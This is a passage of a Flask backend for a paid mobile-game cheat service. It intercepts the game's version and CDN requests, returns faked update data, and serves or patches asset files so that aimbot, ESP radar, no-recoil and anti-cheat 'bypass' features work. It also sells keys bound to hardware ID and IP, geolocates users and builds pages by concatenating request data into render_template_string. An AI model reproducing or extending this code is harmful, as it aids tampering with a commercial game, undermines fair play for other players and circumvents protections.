    return jsonify({'error': 'KEY NÃO ENCONTRADA'}), 400


@app.route('/admin/logout')
@login_required
def logout():
    session.pop('logged_in', None)
    return redirect(url_for('login'))



@app.route('/api/battery/push', methods=['POST'])
def battery_push():
    data = request.json
    battery_queue.append(data)
    return jsonify({"status": "ok"})

@app.route('/api/battery/pop', methods=['GET'])
def battery_pop():
    if battery_queue:
        cmd = battery_queue.popleft()
        return jsonify(cmd)
    return jsonify({"action": "none"})

@app.after_request
def add_cors(resp):
    resp.headers['Access-Control-Allow-Origin'] = '*'
    resp.headers['Access-Control-Allow-Headers'] = 'Content-Type'
    resp.headers['Access-Control-Allow-Methods'] = 'POST, GET, OPTIONS'
    return resp

@app.route('/verify', methods=['OPTIONS'])
def verify_options():
    return '', 204
    

@app.route('/verify', methods=['POST'])
def verify_key():
    client_ip = get_client_ip()
    if tg_is_ip_banned(client_ip):
        return jsonify({'success': False, 'message': 'IP BANNED'}), 403

    data = request.get_json(silent=True) or {}
    key = normalize_key(data.get('key', ''))
    hwid = data.get('serial', 'unknown')

    if not user_configs and not generated_keys:
        load_data()

    if key not in generated_keys:
        return jsonify({'success': False, 'message': 'INVALID KEY'}), 401

    key_data = generated_keys[key]

    # --- ЗАЩИТА ОТ КРАЖИ (HWID) ---
    if 'bound_hwid' in key_data:
        if key_data['bound_hwid'] != hwid:
            return jsonify({'success': False, 'message': 'SECURITY ALERT: HWID MISMATCH (STOLEN MOD)'}), 403
    else:
        key_data['bound_hwid'] = hwid

    # --- ЗАЩИТА ОТ КРАЖИ (IP) ---
    if 'bound_ip' in key_data:
        if key_data['bound_ip'] != client_ip:
            return jsonify({'success': False, 'message': 'SECURITY ALERT: IP MISMATCH (STOLEN MOD)'}), 403
    else:
        key_data['bound_ip'] = client_ip

    # --- ПРОВЕРКА ЛИМИТА IP ---
    # Проверяем лимит только если это НОВЫЙ IP. Если это тот же IP, что и был — пропускаем.
    if client_ip not in key_data['used_ips']:
        if len(key_data['used_ips']) >= key_data['limit']:
            return jsonify({'success': False, 'message': 'LIMIT ATINGIDO (MAX IPs)'}), 401
        key_data['used_ips'].append(client_ip)

    registered_ips[client_ip] = key

    # --- ВЫДАЧА ДОСТУПА ---
    expiry_date = datetime.now() + timedelta(days=key_data['days'])
    key_expiry[client_ip] = expiry_date
    session['unlocked'] = True

    update_user_profile(client_ip)
    save_data()
    tg_notify_login_all(client_ip, key, expiry_date)

    return jsonify({
        'success': True,
        'message': 'OK',
        'expires': expiry_date.isoformat()
    })


@app.route('/.well-known/cf-custom-hostname-challenge/<path:subpath>')
def custom_hostname_challenge(subpath):
    # Токен из панели Cloudflare (HTTP-токен)
    expected_token = "ВСТАВЬ_СЮДА_ТОКЕН_ИЗ_CLOUDFLARE"
    return flask.Response(expected_token, mimetype='text/plain')

# --- ИСПРАВЛЕННЫЙ БЛОК МАРШРУТОВ ---

@app.route('/version', methods=['GET'])
@app.route('/live/version', methods=['GET'])
def handle_version():
    # Отдаем заглушку, которая говорит игре: "Все ок, обновлений нет"
    fake_version_data = {
        "code": 1,
        "msg": "Success",
        "cdn_url": f"https://{request.host}/cdn/live/ABHotUpdates/",
        "backup_cdn_url": f"https://{request.host}/cdn/live/ABHotUpdates/",
        "abhotupdate_cdn_url": f"https://{request.host}/cdn/live/ABHotUpdates/"
    }
    return Response(json.dumps(fake_version_data), status=200, content_type="application/json")

@app.route('/ver.php', methods=['GET'])
@app.route('/live/ver.php', methods=['GET'])
def handle_ver_php():
    client_ip = get_client_ip()
    params = dict(request.args)
    headers = {k: v for k, v in request.headers.items() if k.lower() not in ("host", "content-length")}
    try:
        response = requests.get(VER_PHP_URL, params=params, headers=headers, timeout=60)
        modified = modify_ver_response(response.text, client_ip)
        
        # Принудительно ставим код 1, чтобы игра не ругалась
        try:
            data = json.loads(modified)
            data["code"] = 1
            modified = json.dumps(data)
        except:
            pass
            
        return Response(modified, status=200, content_type="application/json")
    except Exception as e:
        return Response(f"Error: {e}", status=502)


@app.route('/cdn/live/ABHotUpdates/', methods=['GET'])
@app.route('/cdn/live/ABHotUpdates/<path:path>', methods=['GET'])
def handle_cdn(path=""):
    client_ip = get_client_ip()
    config = get_user_config(client_ip)
    safe_path = safe_join_cdn(path)
    if safe_path is None:
        return Response("Invalid path", status=400)
    path = safe_path
    cache_file = os.path.join(BASE_DIR, "cache_res")
    cache_res2_file = os.path.join(BASE_DIR, "cache_res2")
    assetindexer_file = os.path.join(BASE_DIR, "cache_res3")
    if re.compile(r"android_astc/1\.123\.[^/]*/gameassetbundles/avatar/assetindexer").match(path) and os.path.exists(assetindexer_file):
        with open(assetindexer_file, "rb") as f:
            return Response(f.read(), status=200, content_type="application/octet-stream")
    if "cache_res" in path:
        if config.get("HS_NECK", False) and os.path.exists(cache_file):
            with open(cache_file, "rb") as f:
                return Response(f.read(), status=200, content_type="application/octet-stream")
        elif config.get("HS_CHEST", False) and os.path.exists(cache_res2_file):
            with open(cache_res2_file, "rb") as f:
                return Response(f.read(), status=200, content_type="application/octet-stream")
    if "fileinfo" in path:
        target_url = TARGET_BASE_URL + path
        try:
            resp = requests.get(target_url, timeout=60)
            if config.get("HS_NECK", False) or config.get("HS_CHEST", False):
                patched = patch_fileinfo(resp.text, config)
                return Response(patched.encode(), status=200, content_type="binary/octet-stream")
            return Response(resp.content, status=200, content_type="binary/octet-stream")
        except Exception as e:
            return Response(f"Error: {e}", status=502)
    target_url = TARGET_BASE_URL + path
    try:
        resp = requests.get(target_url, timeout=60)
        return Response(resp.content, status=resp.status_code, content_type=resp.headers.get('content-type', 'application/octet-stream'))
    except Exception as e:
        return Response(f"Error: {e}", status=502)


@app.route('/api/get_ui_config', methods=['GET'])
def get_ui_config_api():
    return jsonify(load_ui_config())


@app.route('/api/server_check', methods=['GET'])
def api_server_check():
    status = get_server_status()
    return jsonify(status)


@app.route('/api/status', methods=['GET'])
def api_status():
    client_ip = get_client_ip()
    config = get_user_config(client_ip)
    return jsonify({
        "ip": client_ip, "config": config,
        "key": registered_ips.get(client_ip),
        "expires": key_expiry.get(client_ip, "").isoformat() if client_ip in key_expiry else None,
        "profile": get_user_profile(client_ip)
    })


@app.route('/api/toggle', methods=['POST'])
def api_toggle():
    client_ip = get_client_ip()
    data = request.json
    feature = data.get('feature')
    value = data.get('value')
    feature_map = {
        'hs_neck': 'HS_NECK', 'hs_chest': 'HS_CHEST', 'bypass_v1': 'BYPASSV1', 'backjump_v1': 'BACKJUMPV1',
        'high_sensi': 'HIGH_SENSI', 'zig_zag_move': 'ZIG_ZAG_MOVE', 'speed_run': 'SPEED_RUN', 'high_jump': 'HIGH_JUMP',
        'hp_ap_max': 'HP_AP_MAX', 'loot_master': 'LOOT_MASTER', 'aim_pro': 'AIM_PRO', 'headshot_pro': 'HEADSHOT_PRO',
        'esp_radar': 'ESP_RADAR', 'bypass_pro': 'BYPASS_PRO', 'full_bright_pro': 'FULL_BRIGHT_PRO', 'mega_radar': 'MEGA_RADAR',
        'hint_master': 'HINT_MASTER', 'loud_enemy': 'LOUD_ENEMY', 'quiet_self': 'QUIET_SELF', 'instant_use': 'INSTANT_USE',
        'loot_mega': 'LOOT_MEGA', 'wide_fov': 'WIDE_FOV', 'no_camera_shake': 'NO_CAMERA_SHAKE', 'hud_names_pro': 'HUD_NAMES_PRO',
        'sprint_combo': 'SPRINT_COMBO', 'swim_pro': 'SWIM_PRO', 'fly_glide_pro': 'FLY_GLIDE_PRO', 'fast_switch_pro': 'FAST_SWITCH_PRO',
        'anim_speed_pro': 'ANIM_SPEED_PRO', 'no_recoil_pro': 'NO_RECOIL_PRO', 'vehicle_pro_v3': 'VEHICLE_PRO_V3', 'ballistic_pro': 'BALLISTIC_PRO',
        'emote_master': 'EMOTE_MASTER', 'silent_self': 'SILENT_SELF', 'aware_enemy': 'AWARE_ENEMY', 'uav_super': 'UAV_SUPER',
        'spectator_pro': 'SPECTATOR_PRO', 'jumppad_god': 'JUMPPAD_GOD', 'glider_pro': 'GLIDER_PRO', 'photo_mode_pro': 'PHOTO_MODE_PRO',
        'auto_aim_pro': 'AUTO_AIM_PRO', 'vehicle_god': 'VEHICLE_GOD', 'hit_show_pro': 'HIT_SHOW_PRO', 'multi_ping_pro': 'MULTI_PING_PRO',
        'movement_master_pro': 'MOVEMENT_MASTER_PRO', 'replay_pro': 'REPLAY_PRO', 'view_distance_pro': 'VIEW_DISTANCE_PRO', 'ui_audio_pro': 'UI_AUDIO_PRO',
        'hitmarker_pro': 'HITMARKER_PRO', 'map_marker_pro': 'MAP_MARKER_PRO', 'full_visual_pro': 'FULL_VISUAL_PRO', 'fast_ui_pro': 'FAST_UI_PRO',
        'gameplay_extra': 'GAMEPLAY_EXTRA',
    }
    config_key = feature_map.get(feature)
    if not config_key:
        return jsonify({"error": "RECURSO INVÁLIDO"}), 400
    config = get_user_config(client_ip)
    config[config_key] = value
    save_data()
    return jsonify({"success": True, "ip": client_ip, "feature": feature, "value": value})


@app.route('/api/toggle_all', methods=['POST'])
def api_toggle_all():
    client_ip = get_client_ip()
    data = request.json or {}
    value = bool(data.get('value', False))
    config = get_user_config(client_ip)
    for k in DEFAULT_CONFIG.keys():
        config[k] = value
    save_data()
    return jsonify({"success": True, "count": len(DEFAULT_CONFIG), "value": value})


@app.route('/api/preset/save', methods=['POST'])
def api_preset_save():
    client_ip = get_client_ip()
    data = request.json or {}
    name = str(data.get('name', 'default')).strip()[:32]
    if not name:
        return jsonify({"error": "invalid name"}), 400
    config = get_user_config(client_ip)
    save_preset(client_ip, name, dict(config))
    return jsonify({"success": True, "name": name})


@app.route('/api/preset/load', methods=['POST'])
def api_preset_load():
    client_ip = get_client_ip()
    data = request.json or {}
    name = str(data.get('name', '')).strip()
    ok = apply_preset(client_ip, name)
    if ok:
        return jsonify({"success": True, "config": get_user_config(client_ip)})
    return jsonify({"error": "preset not found"}), 404


@app.route('/api/preset/list', methods=['GET'])
def api_preset_list():
    client_ip = get_client_ip()
    profile = get_user_profile(client_ip)
    return jsonify({"presets": list(profile.get("presets", {}).keys())})


@app.route('/api/ip/check', methods=['GET'])
def api_ip_check():
    client_ip = get_client_ip()
    return jsonify({
        "ip": client_ip, "key": registered_ips.get(client_ip),
        "is_authorized": client_ip in registered_ips,
        "expires": key_expiry.get(client_ip, "").isoformat() if client_ip in key_expiry else None
    })


@app.route('/api/ai/chat', methods=['POST'])
def ai_chat():
    if not OPENAI_API_KEY:
        return jsonify({'error': 'AI nao configurado.'}), 503
    client_ip = get_client_ip()
    if not check_rate_limit(_ai_requests, client_ip, AI_RATE_LIMIT, 3600):
        return jsonify({'error': 'AI limit exceeded.'}), 429
    data = request.get_json(silent=True) or {}
    message = str(data.get('message', ''))[:1500].strip()
    if not message:
        return jsonify({'error': 'Mensagem vazia'}), 400
    history = data.get('history', [])[-10:]
    model_choice = data.get('model', 'gpt-4o-mini')
    if model_choice not in ('gpt-6.3-astra', 'gpt-6.2-sol', 'gpt-6.1-terra', 'gpt-6-luna', 'gpt-4o-mini', 'gpt-4o', 'gpt-3.5-turbo'):
        model_choice = 'gpt-6.3-astra'
    try:
        messages = [{
            "role": "system",
            "content": (
                "You are Tigran AI — full-featured AI assistant like ChatGPT. "
                "Answer ANY question. Detect language and reply in same language."
            )
        }]
        for h in history:
            role = h.get('role', 'user')
            content = str(h.get('content', ''))[:800]
            if role in ('user', 'assistant') and content:
                messages.append({"role": role, "content": content})
        messages.append({"role": "user", "content": message})
        r = requests.post(
            "https://api.openai.com/v1/chat/completions",
            headers={"Authorization": f"Bearer {OPENAI_API_KEY}", "Content-Type": "application/json"},
            json={"model": model_choice, "messages": messages},
            timeout=120)
        if r.status_code != 200:
            return jsonify({'error': f'AI HTTP {r.status_code}'}), 502
        return jsonify({'reply': r.json()['choices'][0]['message']['content']})
    except Exception as e:
        return jsonify({'error': f'AI error: {str(e)[:120]}'}), 500


@app.route('/api/user/info', methods=['GET'])
def user_info():
    client_ip = get_client_ip()
    info = {'ip': client_ip, 'country': None, 'country_code': None, 'city': None,
            'region': None, 'timezone': None, 'lat': None, 'lon': None, 'weather': None}
    try:
        r = requests.get(
            f"http://ip-api.com/json/{client_ip}?fields=status,country,countryCode,regionName,city,timezone,lat,lon",
            timeout=5)
        if r.status_code == 200:
            d = r.json()
            if d.get('status') == 'success':
                info['country'] = d.get('country')
                info['country_code'] = d.get('countryCode')
                info['city'] = d.get('city')
                info['region'] = d.get('regionName')
                info['timezone'] = d.get('timezone')
                info['lat'] = d.get('lat')
                info['lon'] = d.get('lon')
                if info['lat'] and info['lon']:
                    try:
                        w = requests.get(f"https://wttr.in/{info['lat']},{info['lon']}?format=j1", timeout=6)
                        if w.status_code == 200:
                            wd = w.json()
                            cur = wd['current_condition'][0]
                            info['weather'] = {
                                'temp': cur.get('temp_C'), 'feels': cur.get('FeelsLikeC'),
                                'desc': cur.get('weatherDesc', [{}])[0].get('value', ''),
                                'humidity': cur.get('humidity'), 'wind': cur.get('windspeedKmph'),
                                'icon': cur.get('weatherIconUrl', [{}])[0].get('value', ''),
                                'is_day': cur.get('isdaytime', 'yes') == 'yes'
                            }
                    except Exception:
                        pass
    except Exception:
        pass
    return jsonify(info)


@app.route('/')
def landing():
    if session.get('unlocked'):
        return redirect(url_for('dashboard'))
    return render_template_string(KEY_PAGE, error=None)


@app.route('/dashboard')
def dashboard():
    if not session.get('unlocked'):
        return redirect(url_for('landing'))
    return render_template_string(DASHBOARD_PAGE)


@app.route('/ai')
def ai_page():
    return render_template_string(AI_PAGE)


@app.route('/unlock', methods=['POST'])
def unlock():
    return jsonify({'success': False, 'message': 'INFORME UMA KEY VÁLIDA'}), 400


@app.route('/tools')
def tools_page():
    if not session.get('unlocked'):
        return redirect(url_for('landing'))
    try:
        with open(os.path.join(BASE_DIR, 'tools.html'), 'r', encoding='utf-8') as f:
            return f.read()
    except FileNotFoundError:
        return "tools.html not found", 404


@app.route('/manifest.json')
def pwa_manifest():
    try:
        with open(os.path.join(BASE_DIR, 'manifest.json'), 'r', encoding='utf-8') as f:
            return Response(f.read(), mimetype='application/manifest+json')
    except FileNotFoundError:
        return Response('{}', mimetype='application/json')


@app.route('/service-worker.js')
def pwa_sw():
    try:
        with open(os.path.join(BASE_DIR, 'service-worker.js'), 'r', encoding='utf-8') as f:
            return Response(f.read(), mimetype='application/javascript')
    except FileNotFoundError:
        return Response('// not found', mimetype='application/javascript')


# ==================== DONATIONALERTS ====================
DA_CLIENT_ID = os.environ.get("DA_CLIENT_ID", "")
DA_CLIENT_SECRET = os.environ.get("DA_CLIENT_SECRET", "")
DA_REDIRECT_URI = "https://tigranxleomodzofficial-production.up.railway.app/donation_callback"
DA_ACCESS_TOKEN = os.environ.get("DA_ACCESS_TOKEN", "")


@app.route('/donation_callback')
def donation_callback():
    code = request.args.get('code', '')
    if not code:
        return Response(
            "<h1 style='color:#ff2d95;font-family:monospace;padding:40px'>"
            "❌ Нет кода. Попробуй заново.</h1>",
            mimetype='text/html'
        )
    try:
        r = requests.post(
            "https://www.donationalerts.com/oauth/token",
            data={
                "grant_type": "authorization_code",
                "client_id": DA_CLIENT_ID,
                "client_secret": DA_CLIENT_SECRET,
                "redirect_uri": DA_REDIRECT_URI,
                "code": code,
            },
            timeout=30
        )
        token_data = r.json()
        access_token = token_data.get("access_token", "")
        if not access_token:
            return Response(
                f"<h1 style='color:red;font-family:monospace;padding:40px'>"
                f"❌ Ошибка: {token_data}</h1>",
                mimetype='text/html'
            )
        return Response(
            f"<h1 style='color:#22d3ee;font-family:monospace;padding:40px'>"
            f"✅ ACCESS TOKEN получен!</h1>"
            f"<p style='font-family:monospace;padding:0 40px'>"
            f"Скопируй этот токен и сохрани в Railway переменную "
            f"<b>DA_ACCESS_TOKEN</b>:</p>"
            f"<textarea style='width:80%;margin:20px 40px;height:120px;font-family:monospace'>"
            f"{access_token}</textarea>",
            mimetype='text/html'
        )
    except Exception as e:
        return Response(
            f"<h1 style='color:red;font-family:monospace;padding:40px'>"
            f"❌ Ошибка: {e}</h1>",
            mimetype='text/html'
        )
# ==================== / DONATIONALERTS ====================


# ==================== DONATE PAGE ====================
DA_DONATE_URL = "https://www.donationalerts.com/r/tigranmods_2010hack"

@app.route('/donate')
def donate_page():
    client_ip = get_client_ip()
    user_id = client_ip if client_ip else "unknown"

    html = """<!doctype html>
<html lang="ru"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>TIGRAN MODZ · DONATE</title>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">
<style>""" + NEON_CSS + """
.donate-wrap{width:min(560px,100%);padding:40px 32px}
.donate-wrap h1{font-size:38px;margin:8px 0 4px;text-align:center;letter-spacing:-1px}
.donate-wrap .sub{color:var(--muted);text-align:center;font-size:13px;margin-bottom:24px}
.user-box{padding:14px 18px;background:rgba(20,10,30,.6);border:1px solid var(--line);border-radius:14px;font:12px monospace;margin-bottom:20px;text-align:center}
.user-box small{color:var(--muted);font-size:10px;text-transform:uppercase;letter-spacing:2px}
.user-box b{color:var(--p3);font-size:16px;display:block;margin-top:8px;word-break:break-all;font-family:monospace}
.instruction{margin-top:20px;padding:18px;background:rgba(34,211,238,.08);border:1px solid rgba(34,211,238,.3);border-radius:16px;font:12px monospace;color:#c8faff;line-height:1.9}
.instruction>div{display:flex;align-items:flex-start;gap:10px}
.step-num{display:inline-flex;align-items:center;justify-content:center;width:22px;height:22px;min-width:22px;background:linear-gradient(135deg,var(--p1),var(--p3));border-radius:50%;font-weight:900;color:#fff;font-size:11px}
.id-box{margin-top:8px;padding:10px 14px;background:rgba(0,0,0,.5);border-radius:10px;text-align:center;color:#22d3ee;font-weight:900;font-size:14px;letter-spacing:1px;word-break:break-all}
.pay-btn{display:flex;align-items:center;justify-content:center;gap:10px;margin-top:22px;padding:20px;border-radius:16px;background:linear-gradient(135deg,var(--p1),var(--p2));color:#fff;text-align:center;font:900 14px monospace;letter-spacing:2px;text-transform:uppercase;text-decoration:none;cursor:none;box-shadow:0 0 30px rgba(255,45,149,.5);transition:.25s}
.pay-btn:hover{transform:translateY(-2px) scale(1.02);box-shadow:0 0 50px rgba(255,45,149,.85)}
.back-link{display:block;text-align:center;margin-top:18px;color:var(--muted);font:11px monospace;text-decoration:none}
.back-link:hover{color:#fff}
</style></head><body>
<canvas id="neonBg"></canvas><div id="neonCursor"></div><button id="muteBtn">🔊</button>
<div class="wrap"><main class="donate-wrap glass fade-in">
<div class="label" style="text-align:center;font:700 10px monospace;letter-spacing:3px;color:var(--p3);text-transform:uppercase">Поддержка проекта</div>
<h1 class="neon-text">ДОНАТ</h1>
<p class="sub">Помоги проекту — получи бонусный ключ</p>

<div class="user-box">
<small>Твой ID для комментария</small>
<b>""" + user_id + """</b>
</div>

<div class="instruction">
<div><span class="step-num">1</span><span>Нажми <b style="color:#fff">«Перейти к оплате»</b> ниже</span></div>
<div style="margin-top:10px"><span class="step-num">2</span><span>Введи сумму доната</span></div>
<div style="margin-top:10px"><span class="step-num">3</span><span>В поле <b style="color:#fff">«Сообщение»</b> вставь свой ID:</span></div>
<div class="id-box">""" + user_id + """</div>
<div style="margin-top:10px"><span class="step-num">4</span><span>Оплати — <b style="color:#fff">ключ выдастся автоматически</b></span></div>
</div>

<a href=""" + DA_DONATE_URL + """ class="pay-btn" target="_blank" rel="noopener">
<i class="fa-solid fa-heart"></i> Перейти к оплате
</a>

<a href="/dashboard" class="back-link"><i class="fa-solid fa-arrow-left"></i> Вернуться в панель</a>
</main></div>
<script>""" + NEON_JS + """</script></body></html>"""

    return render_template_string(html)
# ==================== / DONATE PAGE ====================


@app.route('/tools/<path:filename>')
def tools_assets(filename):
    try:
        with open(os.path.join(BASE_DIR, filename), 'rb') as f:
            return Response(f.read())
    except FileNotFoundError:
        return "Not found", 404


# ==================== NEON CSS/JS ====================
NEON_CSS = """
:root{--bg:#05030a;--panel:rgba(20,10,30,.6);--line:rgba(255,45,149,.25);--ink:#f5f3f7;--muted:#a08fa8;--p1:#ff2d95;--p2:#a855f7;--p3:#22d3ee}
*{box-sizing:border-box;margin:0;padding:0}
html,body{min-height:100vh;overflow-x:hidden}
body{background:var(--bg);color:var(--ink);font-family:'Inter','Segoe UI',Arial,sans-serif;position:relative;cursor:none}
#neonBg{position:fixed;inset:0;z-index:0;pointer-events:none}
#neonCursor{position:fixed;width:26px;height:26px;border-radius:50%;border:2px solid var(--p1);box-shadow:0 0 18px var(--p1),inset 0 0 12px var(--p1);pointer-events:none;z-index:9999;transition:transform .08s ease;transform:translate(-50%,-50%);mix-blend-mode:screen}
#neonCursor:after{content:"";position:absolute;top:50%;left:50%;width:4px;height:4px;border-radius:50%;background:var(--p3);box-shadow:0 0 10px var(--p3);transform:translate(-50%,-50%)}
.wrap{position:relative;z-index:2;min-height:100vh;display:grid;place-items:center;padding:24px}
.glass{background:var(--panel);backdrop-filter:blur(18px);-webkit-backdrop-filter:blur(18px);border:1px solid var(--line);border-radius:24px;box-shadow:0 0 60px rgba(255,45,149,.15),0 20px 60px rgba(0,0,0,.6);position:relative;overflow:hidden}
.glass:before{content:"";position:absolute;inset:0;border-radius:inherit;padding:1px;background:linear-gradient(135deg,rgba(255,45,149,.6),transparent 40%,transparent 60%,rgba(34,211,238,.5));-webkit-mask:linear-gradient(#000 0 0) content-box,linear-gradient(#000 0 0);-webkit-mask-composite:xor;mask-composite:exclude;pointer-events:none}
.neon-text{background:linear-gradient(90deg,var(--p1),var(--p2),var(--p3));-webkit-background-clip:text;background-clip:text;color:transparent;animation:neonHue 6s linear infinite}
@keyframes neonHue{0%{filter:hue-rotate(0)}100%{filter:hue-rotate(360deg)}}
.pulse{animation:pulse 2s ease-in-out infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.6}}
.fade-in{animation:fadeIn .8s ease both}
@keyframes fadeIn{from{opacity:0;transform:translateY(20px)}to{opacity:1;transform:translateY(0)}}
.glow-btn{position:relative;padding:16px 24px;border:0;border-radius:14px;background:linear-gradient(135deg,var(--p1),var(--p2));color:#fff;font-weight:900;letter-spacing:1.5px;text-transform:uppercase;cursor:none;overflow:hidden;transition:.25s;box-shadow:0 0 22px rgba(255,45,149,.5),0 8px 24px rgba(168,85,247,.35)}
.glow-btn:hover{transform:translateY(-2px) scale(1.02);box-shadow:0 0 40px rgba(255,45,149,.85),0 12px 30px rgba(168,85,247,.5)}
.field{position:relative;margin:18px 0}
.field label{display:block;font:700 10px monospace;letter-spacing:3px;color:var(--muted);margin-bottom:9px;text-transform:uppercase}
.field input{width:100%;padding:15px 16px;border-radius:12px;border:1px solid var(--line);background:rgba(5,3,10,.7);color:var(--ink);outline:none;font:inherit;transition:.25s}
.field input:focus{border-color:var(--p1);box-shadow:0 0 0 4px rgba(255,45,149,.15),0 0 25px rgba(255,45,149,.3)}
.scan{position:absolute;left:0;right:0;height:2px;background:linear-gradient(90deg,transparent,var(--p3),transparent);animation:scan 4s linear infinite;opacity:.6}
@keyframes scan{0%{top:0}100%{top:100%}}
#aiBtn{position:fixed;bottom:22px;right:22px;width:62px;height:62px;border-radius:50%;background:linear-gradient(135deg,var(--p1),var(--p3));border:0;color:#fff;font-size:22px;cursor:none;z-index:9998;box-shadow:0 0 30px rgba(255,45,149,.7);animation:pulse 2.4s infinite}
#aiPanel{position:fixed;bottom:96px;right:22px;width:min(370px,92vw);max-height:70vh;background:rgba(15,8,22,.95);backdrop-filter:blur(16px);border:1px solid var(--line);border-radius:20px;z-index:9998;display:none;flex-direction:column;box-shadow:0 0 50px rgba(168,85,247,.5)}
#aiPanel.open{display:flex;animation:fadeIn .3s ease}
#aiHead{padding:14px 18px;border-bottom:1px solid var(--line);font:800 11px monospace;letter-spacing:2px;display:flex;justify-content:space-between;align-items:center;color:var(--p3)}
#aiLog{flex:1;overflow-y:auto;padding:14px;display:flex;flex-direction:column;gap:10px;font-size:13px}
#aiLog .m{padding:9px 12px;border-radius:12px;max-width:85%;line-height:1.45;word-wrap:break-word}
#aiLog .u{align-self:flex-end;background:linear-gradient(135deg,var(--p1),var(--p2));color:#fff}
#aiLog .a{align-self:flex-start;background:rgba(34,211,238,.12);border:1px solid rgba(34,211,238,.3);color:#c8faff}
#aiForm{display:flex;border-top:1px solid var(--line)}
#aiInput{flex:1;padding:13px;background:transparent;border:0;color:#fff;outline:none;font:inherit}
#aiSend{padding:0 18px;background:linear-gradient(135deg,var(--p1),var(--p3));border:0;color:#fff;cursor:none;font-weight:900}
#muteBtn{position:fixed;top:18px;right:18px;z-index:9999;width:42px;height:42px;border-radius:50%;background:rgba(15,8,22,.85);border:1px solid var(--line);color:var(--p3);cursor:none;font-size:16px}
@media(max-width:720px){ #neonCursor{display:none}body{cursor:auto}}
"""

NEON_JS = """
(function(){
  const cur=document.getElementById('neonCursor');
  if(cur&&window.matchMedia('(pointer:fine)').matches){
    window.addEventListener('mousemove',e=>{cur.style.left=e.clientX+'px';cur.style.top=e.clientY+'px'});
    document.querySelectorAll('button,a,input').forEach(el=>{
      el.addEventListener('mouseenter',()=>cur.style.transform='translate(-50%,-50%) scale(1.6)');
      el.addEventListener('mouseleave',()=>cur.style.transform='translate(-50%,-50%) scale(1)');
    });
  } else if(cur){cur.style.display='none'}
  const c=document.getElementById('neonBg');
  if(c){
    const x=c.getContext('2d');let w,h,ps=[];
    function rs(){w=c.width=innerWidth;h=c.height=innerHeight;ps=[];const n=Math.min(70,Math.floor(w/22));for(let i=0;i<n;i++)ps.push({x:Math.random()*w,y:Math.random()*h,vx:(Math.random()-.5)*.4,vy:(Math.random()-.5)*.4,r:Math.random()*1.8+.4,c:['#ff2d95','#a855f7','#22d3ee'][Math.floor(Math.random()*3)]})}
    function lp(){x.clearRect(0,0,w,h);for(const p of ps){p.x+=p.vx;p.y+=p.vy;if(p.x<0||p.x>w)p.vx*=-1;if(p.y<0||p.y>h)p.vy*=-1;x.beginPath();x.arc(p.x,p.y,p.r,0,7);x.fillStyle=p.c;x.shadowBlur=12;x.shadowColor=p.c;x.fill()}for(let i=0;i<ps.length;i++)for(let j=i+1;j<ps.length;j++){const dx=ps[i].x-ps[j].x,dy=ps[i].y-ps[j].y,d=Math.hypot(dx,dy);if(d<130){x.beginPath();x.moveTo(ps[i].x,ps[i].y);x.lineTo(ps[j].x,ps[j].y);x.strokeStyle='rgba(168,85,247,'+(1-d/130)*.18+')';x.lineWidth=.6;x.stroke()}}requestAnimationFrame(lp)}
    addEventListener('resize',rs);rs();lp();
  }
  let ac=null,muted=localStorage.getItem('tnm_mute')==='1';
  function AC(){if(!ac){try{ac=new (window.AudioContext||window.webkitAudioContext)()}catch(e){}}return ac}
  function tone(f,d,type,vol){if(muted)return;const a=AC();if(!a)return;const o=a.createOscillator(),g=a.createGain();o.type=type||'sine';o.frequency.value=f;g.gain.value=vol||.05;o.connect(g);g.connect(a.destination);const t=a.currentTime;g.gain.setValueAtTime(0,t);g.gain.linearRampToValueAtTime(vol||.05,t+.01);g.gain.exponentialRampToValueAtTime(.0001,t+d);o.start(t);o.stop(t+d)}
  window.playHover=()=>tone(880,.05,'sine',.02);
  window.playClick=()=>tone(520,.12,'square',.04);
  window.playSuccess=()=>{tone(523,.15,'sine',.06);setTimeout(()=>tone(659,.15,'sine',.06),90);setTimeout(()=>tone(784,.3,'sine',.06),180)};
  window.playError=()=>{tone(180,.25,'sawtooth',.05);setTimeout(()=>tone(120,.35,'sawtooth',.05),120)};
  document.querySelectorAll('button,input,a').forEach(el=>{
    el.addEventListener('mouseenter',playHover);
    el.addEventListener('click',playClick);
  });
  const mb=document.getElementById('muteBtn');
  if(mb){mb.textContent=muted?'🔇':'🔊';mb.onclick=()=>{muted=!muted;localStorage.setItem('tnm_mute',muted?'1':'0');mb.textContent=muted?'🔇':'🔊';if(!muted)playClick()}}
  if(document.body.dataset.ai==='1'){
    const b=document.createElement('button');b.id='aiBtn';b.innerHTML='<i class="fa-solid fa-robot"></i>';document.body.appendChild(b);
    const p=document.createElement('div');p.id='aiPanel';p.innerHTML='<div id="aiHead"><span>◉ AI ASSISTANT</span><span style="cursor:pointer" id="aiX">✕</span></div><div id="aiLog"><div class="m a">Hello! I am AI assistant.</div></div><form id="aiForm"><input id="aiInput" placeholder="Ask..." autocomplete="off"><button id="aiSend" type="submit">▶</button></form>';
    document.body.appendChild(p);
    let hist=[];
    b.onclick=()=>{p.classList.toggle('open');playClick();document.getElementById('aiInput').focus()};
    document.getElementById('aiX').onclick=()=>p.classList.remove('open');
    document.getElementById('aiForm').onsubmit=async e=>{
      e.preventDefault();const inp=document.getElementById('aiInput'),log=document.getElementById('aiLog');
      const msg=inp.value.trim();if(!msg)return;inp.value='';
      log.insertAdjacentHTML('beforeend','<div class="m u"></div>');log.lastChild.textContent=msg;
      log.insertAdjacentHTML('beforeend','<div class="m a pulse">...</div>');log.scrollTop=log.scrollHeight;
      try{
        const r=await fetch('/api/ai/chat',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({message:msg,history:hist})});
        const d=await r.json();log.lastChild.remove();
        if(d.reply){log.insertAdjacentHTML('beforeend','<div class="m a"></div>');log.lastChild.textContent=d.reply;hist.push({role:'user',content:msg},{role:'assistant',content:d.reply});playSuccess()}
        else{log.insertAdjacentHTML('beforeend','<div class="m a" style="color:#ff8e8e"></div>');log.lastChild.textContent='⚠ '+(d.error||'Error');playError()}
      }catch(err){log.lastChild.remove();log.insertAdjacentHTML('beforeend','<div class="m a" style="color:#ff8e8e">⚠ Failed</div>');playError()}
      log.scrollTop=log.scrollHeight;
    };
  }
})();
"""


# ==================== HTML PAGES ====================
LOGIN_PAGE = """<!doctype html>
